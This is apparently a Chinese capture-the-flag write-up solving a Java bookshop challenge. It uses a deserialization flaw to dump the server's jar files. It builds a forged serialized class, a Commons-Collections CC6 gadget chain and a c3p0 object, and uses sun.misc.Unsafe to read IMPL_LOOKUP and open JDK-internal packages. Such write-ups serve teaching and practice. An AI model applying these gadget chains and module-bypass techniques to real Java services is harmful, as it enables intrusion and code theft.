# 小蓝鲨的挑战 Writeup

回到题面，出题人的思路是通过点亮三本书得到 flag。但是由于前端非常干净，甚至没有任何类名的泄露，所以黑盒测试显得十分困难。虽然舍近求远，还是通过反序列化漏洞拉取了源码并进行反编译。
![bookshop.png](trace/bookshop.png)

一次拉取全部会 502，分两次拉取并依次解码：
```java title="pull.java"
    byte[] jar_* = Files.readAllBytes(Paths.get("/opt/bookshop/*.jar"));
    echo(Base64.getEncoder().encodeToString(jar_*) + "\n");
```

curl -s -m 60 -X POST --data-urlencode "b64@Jetty_reflect/payloads/pull.txt" http://容器/reflect/ -o originals/payloads/pull.b64
```bash
sed -n '1p' pull.b64 | base64 -d > cc.jar
```

## 1.cc 门

SerialKiller 中列出了输入流的黑名单，有一个公开声明的可被序列化的 ShelfNote 类和一个判断是否点亮 cc 门的 CcBook 类。
```java title="ShelfNote.java"
    public ShelfNote() {
        SPOKEN.set(Boolean.TRUE);
    }

    public static boolean spoken() {
        boolean hit = Boolean.TRUE.equals(SPOKEN.get());
        SPOKEN.remove();
        return hit;
    }

    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        in.defaultReadObject();
    }

    public String deliver() {
        return Shell.submit("cc", this.spoken);
    }
```

```java title="CcBook.java"
                byte[] raw = Servlet.body(req);
                Object obj = SerialKiller.deserialize(raw);
                if (obj instanceof ShelfNote) {
                    ShelfNote note = (ShelfNote)obj;
                    note.deliver();
                } else if (ShelfNote.spoken()) {
                    Shell.submit("cc", "FactoryTransformer#InstantiateFactory".getBytes(StandardCharsets.UTF_8));
                }
```

从判断条件可以看出，有两条途径可以实现 submit("cc", spoken)，一个是伪造 ShelfNote 类对象，另一个是利用 CC6 链。
伪造 ShelfNote 类对象，口令从源码抄：
```java title="ShelfNote.java"
package ctf.blueshark.book;
import java.io.*;
import java.nio.charset.StandardCharsets;

public final class ShelfNote implements Serializable {
  private static final long serialVersionUID = 1L;
  private byte[] spoken = "FactoryTransformer#InstantiateFactory".getBytes(StandardCharsets.UTF_8);
}
```

编译，序列化，投递，第一本书点亮。
同样也可以构造 CC6 链， 通过清空 key 键触发 transform，传参后调用构造器，执行 SPOKEN.set(Boolean.TRUE)：
```java title="MakeCC6.java"
    Transformer t = new FactoryTransformer(new InstantiateFactory(ShelfNote.class));
    Map inner = new HashMap();
    Map lazy = LazyMap.decorate(inner, t);
    TiedMapEntry entry = new TiedMapEntry(lazy, "key");
    HashSet set = new HashSet();		//也可以用 HashMap 或 Hashtable
    set.add(entry);
    inner.clear();
```

CC6 引用链：`set` 通过 `add(entry)` 串起 `lazy`，而 `lazy` 的 `factory` 里存着 `t`，`t` 又是 `InstantiateFactory` 构造出来的，`InstantiateFactory` 的目标类就是 `ShelfNote.class`。所以 `writeObject(set)` 会沿这些引用字段递归，把整条链写进流：

| 环节 | 对象 | 引用字段 | 下一环 |
|---|---|---|---|
| 1 | `set`（HashSet） | `add(entry)` | entry |
| 2 | `entry`（TiedMapEntry） | `map` | lazy |
| 3 | `lazy`（LazyMap.decorate） | `factory` | t |
| 4 | `t`（FactoryTransformer） | `iFactory` | InstantiateFactory |
| 5 | `InstantiateFactory` | `iClassToInstantiate` | ShelfNote.class |

## 2.random 门

下面看点亮 random 门的判断条件：
```java title="KleeBook.java"
                try (ObjectInputStream in = new ObjectInputStream(new ByteArrayInputStream(Servlet.body(req)));){
                    back = in.readObject();
                }
                if (KleeBook.INSCRIPTION.equals(KleeBook.nested(back))) {
                    Shell.submit("random", KleeBook.INSCRIPTION.getBytes(StandardCharsets.UTF_8));
                }
```

再找到 nested 方法：
```java title="KleeBook.java"
            Object value = ((Map)back.getClass().getMethod("getUserOverrides", new Class[0]).invoke(back, new Object[0])).get("word");
            return value instanceof String ? (String)value : null;
```

注意到是不验类型、只验形状的鸭子类型，且口令为 INSCRIPTION = "c3p0#PoolBackedDataSource"。现成库 c3p0 的 WrapperConnectionPoolDataSource有个 public Map getUserOverrides()，正好是判定要的方法名和返回类型。构造 WCPDS 子类：
```java title="MakeC3.java"
    WrapperConnectionPoolDataSource ds = new WrapperConnectionPoolDataSource();

    Map<String,String> m = new HashMap<String,String>();
    m.put("word", "c3p0#PoolBackedDataSource");

    Field f = WrapperConnectionPoolDataSource.class.getDeclaredField("userOverrides");
    f.setAccessible(true);
    f.set(ds, m);
```

序列化，投递，第二本书也被点亮。
## 3.reflect 门

判定层在 ModuleGate.java:
```java title="ModuleGate.java"
    public static final String INSCRIPTION = "IMPL_LOOKUP#staticFieldOffset";
    public static final String TARGET = "jdk.internal.access.SharedSecrets";
    public static final String METHOD = "getJavaLangAccess";
    ...
            if (!(in.readObject() instanceof Carrier)) return "not a Carrier";
        ...
            Class<?> secrets = Class.forName(TARGET);
            Method method = secrets.getMethod(METHOD, new Class[0]);
            method.setAccessible(true);
            Object access = method.invoke(null, new Object[0]);
            if (access != null) return Shell.submit("reflect", INSCRIPTION.getBytes(StandardCharsets.UTF_8));
```

这次面对的是一个 JPMS 模块系统，我们需要反射调一个 JDK 内部系统，但默认被拦死。口令"IMPL_LOOKUP#staticFieldOffset"提示我们利用 Lookup 鉴权造句柄，所以首先要拿到"IMPL_LOOKUP"的内存地址。由于 jdk.internal.misc.Unsafe 只 qualified exports 给指定的 JDK 模块，没有给 unnamed，而sun.misc 在 jdk.unsupported 模块，这个模块明确 opens sun.misc to ALL-UNNAMED，所以先拿 unsafe 实例：
```java title="Rf.java"
    Class<?> suc = Class.forName("sun.misc.Unsafe");   // 用字符串加载，避免编译期强依赖
    Field f = suc.getDeclaredField("theUnsafe");        // 拿单例字段
    f.setAccessible(true);                              // 压制 private 访问检查
    Object unsafe = f.get(null);                        // static 字段，传 null 取单例
```

利用 unsafe 获取"IMPL_LOOKUP"的基址和偏移，直接从 JVM 内存里把对象引用读出来：
```java title="Rf.java"
    Field lf = MethodHandles.Lookup.class.getDeclaredField("IMPL_LOOKUP");
    long off = (Long) call(unsafe, "staticFieldOffset", new Class<?>[]{Field.class}, lf);
    Object base = call(unsafe, "staticFieldBase", new Class<?>[]{Field.class}, lf);
    MethodHandles.Lookup impl = (MethodHandles.Lookup) call(
        unsafe, "getObject", new Class<?>[]{Object.class, long.class}, base, off);
```

拿 java.base 的 Module 对象，利用 Lookup 鉴权往 java.base 的 opens 表加一行 jdk.internal.access → ALL-UNNAMED：
```java title="Rf.java"
    Object javaBase = String.class.getModule();
    Method iam = Module.class.getDeclaredMethod(
      "implAddOpensToAllUnnamed", String.class);		//取私有方法 implAddOpensToAllUnnamed(String)
    impl.unreflect(iam).invoke(javaBase, "jdk.internal.access");			//Method 转 MethodHandle 并执行
```

编译，传入 Carrier 类对象序列化，投递，三本书成功点亮，暗门打开。
![success.png](trace/success.png)
